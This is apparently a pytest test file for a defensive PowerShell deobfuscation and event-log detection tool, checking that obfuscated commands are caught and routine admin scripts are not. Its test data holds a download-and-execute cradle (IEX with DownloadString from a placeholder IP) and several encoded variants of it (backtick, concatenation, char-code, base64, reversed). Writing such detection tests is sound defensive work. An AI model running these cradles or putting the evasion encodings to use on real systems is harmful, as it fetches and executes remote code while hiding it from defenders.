"""Obfuscation-resistance tests.

Each test in the first section encodes the SAME malicious command a different
way. Plain substring matching catches only the first one; every other form
defeated the v3 rules entirely. These are regression tests for that gap.

The second section is the counterweight: legitimate administrative commands
must not be dragged in by the new logic. A deobfuscator that flags every script
is worse than no deobfuscator at all.
"""

from __future__ import annotations

import base64

import pytest

from config import DetectionConfig
from deobfuscate import (
    deobfuscate,
    normalize,
    obfuscation_signals,
    shannon_entropy,
)
from detections import run_detections

CFG = DetectionConfig()

# The command every obfuscated variant below is hiding.
PAYLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')"


def b64_ps(text: str) -> str:
    """PowerShell -EncodedCommand format: base64 of UTF-16LE."""
    return base64.b64encode(text.encode("utf-16-le")).decode()


def layers_contain(command: str, needle: str) -> bool:
    return needle.lower() in " ".join(deobfuscate(command).layers).lower()


# =========================================================================
# Evasion techniques -- every one must be seen through
# =========================================================================

@pytest.mark.parametrize("name,command", [
    ("plain",          PAYLOAD),
    ("backticks",      "I`E`X (New-Object Net.We`bClient).Download`String('http://x')"),
    ("concatenation",  "('I'+'E'+'X')(New-Object Net.WebClient).('Download'+'String')('http://x')"),
    ("char codes",     "&([char]73+[char]69+[char]88)(New-Object Net.WebClient).DownloadString('http://x')"),
    ("format operator", """("{1}{0}" -f 'EX','I')(New-Object Net.WebClient).DownloadString('http://x')"""),
    ("case randomized", "iEx (nEw-ObJeCt nEt.wEbClIeNt).dOwNlOaDsTrInG('http://x')"),
    ("whitespace pad", "IEX     (  New-Object   Net.WebClient  ).DownloadString( 'http://x' )"),
])
def test_obfuscated_variants_still_reveal_keywords(name, command):
    """The hidden keyword must surface in at least one deobfuscated layer."""
    assert layers_contain(command, "iex") or layers_contain(command, "downloadstring"), name


def test_base64_encoded_command_is_decoded():
    command = f"powershell.exe -nop -w hidden -enc {b64_ps(PAYLOAD)}"
    result = deobfuscate(command)
    assert result.decoded_payloads, "base64 -enc payload was not decoded"
    assert "downloadstring" in result.decoded_payloads[0].lower()


def test_nested_base64_is_decoded_recursively():
    """Payloads nest: encoded command whose output is another encoded command."""
    inner = f"powershell -enc {b64_ps(PAYLOAD)}"
    outer = f"powershell -enc {b64_ps(inner)}"
    result = deobfuscate(outer)
    assert result.depth >= 2
    assert any("downloadstring" in p.lower() for p in result.decoded_payloads)


def test_frombase64string_form_is_decoded():
    command = (f"$b=[Convert]::FromBase64String('{base64.b64encode(PAYLOAD.encode()).decode()}');"
               "IEX([Text.Encoding]::UTF8.GetString($b))")
    result = deobfuscate(command)
    assert result.decoded_payloads


def test_reversed_string_is_examined():
    reversed_payload = PAYLOAD[::-1]
    command = f"IEX (\"{reversed_payload}\"[-1..-200] -join '')"
    assert layers_contain(command, "downloadstring")


def test_decoding_is_bounded_and_does_not_hang():
    """A pathological input must not loop forever (bounded layers/size)."""
    nasty = "powershell -enc " + b64_ps("powershell -enc " + "A" * 5000)
    result = deobfuscate(nasty)
    assert result.depth <= 5


# =========================================================================
# Obfuscation as a signal in its own right
# =========================================================================

def test_signals_detect_backtick_shattering():
    assert any("backtick" in s for s in obfuscation_signals("I`E`X `Ne`w-Ob`ject"))


def test_signals_detect_concatenation():
    assert any("concatenation" in s for s in
               obfuscation_signals("$x='a'+'b'; $y='c'+'d'; $z='e'+'f'"))


def test_signals_detect_char_codes():
    assert any("[char]" in s for s in
               obfuscation_signals("[char]73+[char]69+[char]88+[char]65"))


def test_signals_detect_large_base64_blob():
    assert any("base64" in s for s in obfuscation_signals("powershell -enc " + "QQBB" * 40))


def test_signals_detect_replace_chains():
    assert any("-replace" in s for s in
               obfuscation_signals("$a -replace 'x','y' -replace 'q','r' -replace 'm','n'"))


def test_entropy_separates_encoded_from_prose():
    """A real encoded payload is high-entropy; ordinary script text is not.

    Note the blob must be RANDOM: base64 of a repeating pattern is itself
    repetitive and scores low, which is correct behaviour for this metric.
    """
    import os
    prose = "Get-Service | Where-Object Status -eq Running | Select-Object Name"
    blob = base64.b64encode(os.urandom(600)).decode()
    assert shannon_entropy(blob) > shannon_entropy(prose)


def test_entropy_is_low_for_repetitive_text():
    """Guard against a naive 'long string = suspicious' heuristic."""
    assert shannon_entropy("AAAAAAAAAAAAAAAAAAAAAAAA") < 1.0


def test_normalize_strips_backticks_and_joins_concats():
    assert "IEX" in normalize("I`E`X")
    assert "IEX" in normalize("'I'+'E'+'X'").replace("'", "")


# =========================================================================
# Detection integration
# =========================================================================

def _fire(command, event_id=4104, make_event=None):
    e = make_event(event_id, command_line=command,
                   raw={"ScriptBlockText": command, "CommandLine": command})
    active, suppressed = run_detections([e], CFG)
    return {d.detection_id: d for d in active}, suppressed


def test_backticked_command_is_detected(make_event):
    found, _ = _fire("I`E`X (New-Object Net.We`bClient).Download`String('http://x')",
                     make_event=make_event)
    assert "EVTX-4104" in found


def test_base64_command_is_critical_and_shows_decoded_payload(make_event):
    found, _ = _fire(f"powershell -nop -w hidden -enc {b64_ps(PAYLOAD)}", make_event=make_event)
    det = found["EVTX-4104"]
    assert det.severity == "critical"
    assert "DECODED" in det.evidence
    assert "downloadstring" in det.evidence.lower()


def test_obfuscation_finding_is_suppressed_when_keywords_already_reported(make_event):
    """One command must produce one finding, not two."""
    found, suppressed = _fire(f"powershell -nop -w hidden -enc {b64_ps(PAYLOAD)}",
                              make_event=make_event)
    assert "EVTX-OBFUS" not in found
    assert any(d.detection_id == "EVTX-OBFUS" and d.suppressed_by == "EVTX-4104"
               for d in suppressed)


def test_novel_payload_with_no_known_keywords_is_still_flagged(make_event):
    """THE arms-race case: heavily obfuscated, but containing no catalogued
    keyword at all. Keyword matching alone is blind here; the concealment
    itself must carry the detection."""
    novel = ("$a='Ge'+'t-Pr'+'oc'; $b=[char]101+[char]120+[char]102; "
             "&(`$a) | %{$_.Na`me -replace 'x','y' -replace 'q','r'}")
    found, _ = _fire(novel, make_event=make_event)
    assert "EVTX-OBFUS" in found, "obfuscated novel payload was not detected"
    assert found["EVTX-OBFUS"].mitre_technique == "T1027.010"


def test_severity_is_weighted_by_evidence(make_event):
    """One keyword and no hiding is context; decoded payload plus hiding is critical."""
    one_kw, _ = _fire("Invoke-WebRequest -Uri https://internal.corp/p.msi -OutFile p.msi",
                      make_event=make_event)
    assert one_kw["EVTX-4104"].severity == "medium"

    loud, _ = _fire(f"powershell -nop -w hidden -enc {b64_ps(PAYLOAD)}", make_event=make_event)
    assert loud["EVTX-4104"].severity == "critical"


def test_obfuscation_threshold_is_configurable(make_event):
    """An environment that legitimately uses encoded commands can raise the bar."""
    command = "$a='x'+'y'; $b='p'+'q'; $c=`Get-Date`"
    e = make_event(4104, command_line=command, raw={"ScriptBlockText": command})
    lenient = DetectionConfig(obfuscation_min_signals=99)
    ids = {d.detection_id for d in run_detections([e], lenient)[0]}
    assert "EVTX-OBFUS" not in ids


# =========================================================================
# BENIGN GUARD -- legitimate administration must not be swept up
# =========================================================================

@pytest.mark.parametrize("command", [
    "Get-ChildItem C:\\Users | Sort-Object LastWriteTime",
    "Get-Service | Where-Object {$_.Status -eq 'Running'} | Export-Csv out.csv",
    "$env:COMPUTERNAME; Get-Date -Format 'yyyy-MM-dd'",
    "Get-ChildItem -Force | ? { $_.Attributes -match 'Hidden' }",
    "$c = Get-Content .\\config.json | ConvertFrom-Json; $c.Name",
    "New-Item -Path C:\\temp\\logs -ItemType Directory -Force",
    "Get-EventLog -LogName System -Newest 50 | Format-Table",
])
def test_benign_admin_scripts_are_not_flagged_as_obfuscated(command):
    assert not obfuscation_signals(command), f"benign command flagged: {command}"


@pytest.mark.parametrize("command", [
    "Get-ChildItem C:\\Users | Sort-Object LastWriteTime",
    "Get-Service | Where-Object {$_.Status -eq 'Running'}",
    "$env:COMPUTERNAME; Get-Date",
])
def test_benign_admin_scripts_produce_no_findings(command, make_event):
    found, _ = _fire(command, make_event=make_event)
    assert "EVTX-4104" not in found
    assert "EVTX-OBFUS" not in found


def test_legitimate_single_keyword_is_context_not_alarm(make_event):
    """Internal patch download uses a matching keyword but is routine: it should
    be reported as medium context, never high."""
    found, _ = _fire("Invoke-WebRequest -Uri https://internal.corp/patch.msi -OutFile C:\\t\\p.msi",
                     make_event=make_event)
    assert found["EVTX-4104"].severity == "medium"


def test_empty_and_none_commands_are_safe():
    assert deobfuscate("").layers == [""]
    assert obfuscation_signals("") == []
    assert shannon_entropy("") == 0.0


# =========================================================================
# Bundled demo sample
# =========================================================================

def test_obfuscated_sample_detects_all_variants_and_stays_quiet_on_benign():
    """The shipped demo log holds 5 obfuscated commands and 2 legitimate admin
    scripts. All five must be found; neither benign script may be flagged."""
    from pathlib import Path

    from parsers import parse_file

    sample = Path(__file__).resolve().parent.parent / "sample_logs" / "obfuscated_sample.json"
    events = parse_file(sample)
    assert len(events) == 7

    active, _ = run_detections(events, CFG)
    flagged = {d.detection_id for d in active}
    assert "EVTX-4104" in flagged
    assert "EVTX-4688" in flagged
    assert "EVTX-OBFUS" in flagged, "the novel keyword-free payload must still be caught"

    # Exactly the five obfuscated records are reported; the two benign ones are not.
    reported_records = {r for d in active for r in d.related_records}
    assert len(reported_records) == 5, f"expected 5 flagged events, got {sorted(reported_records)}"
    assert 5 not in reported_records and 6 not in reported_records, "benign scripts were flagged"
